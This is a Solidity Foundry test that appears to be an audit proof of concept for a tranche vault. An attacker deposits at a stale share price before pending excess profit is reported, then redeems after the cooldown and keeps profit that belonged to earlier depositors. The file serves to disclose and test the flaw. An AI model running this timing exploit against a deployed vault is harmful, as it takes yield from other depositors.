// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import "../../../src/test/utils/Setup.sol";
import {ITrancheStrategy} from "../../../src/interfaces/ITrancheStrategy.sol";

contract PendingExcessDilutionPoC is Setup {
    function test_PoC_PendingExcessDepositorCapturesPriorSettlementProfit() public {
        _depositA(alice, 70e18);
        _depositB(bob, 20e18);
        _depositE(eve, 1e18);

        skip(SECONDS_PER_YEAR);
        _simulateRiskyPnL(int256(54e17));
        _settle();

        uint256 pendingBefore = controller.pendingExcess(address(eTranche));
        assertApproxEqAbs(pendingBefore, 945_000_000_000_000_000, 1e15, "E pending excess");
        assertEq(ITrancheStrategy(address(eTranche)).totalAssets(), 1e18, "pending excluded before report");

        uint256 attackerDeposit = 1e18;
        uint256 attackerShares = _depositE(carol, attackerDeposit);
        assertEq(attackerShares, attackerDeposit, "attacker buys at stale PPS");

        _reportTranches();

        uint256 attackerValueAfterReport = ITrancheStrategy(address(eTranche)).convertToAssets(attackerShares);
        assertGt(attackerValueAfterReport, attackerDeposit + 47e16, "attacker captured prior pending excess");

        vm.prank(carol);
        eTranche.startCooldown(attackerShares);
        skip(14 days);

        vm.prank(carol);
        ITrancheStrategy(address(eTranche)).redeem(attackerShares, carol, carol);

        assertGt(asset.balanceOf(carol), attackerDeposit + 47e16, "attacker exits with profit from old excess");
    }
}
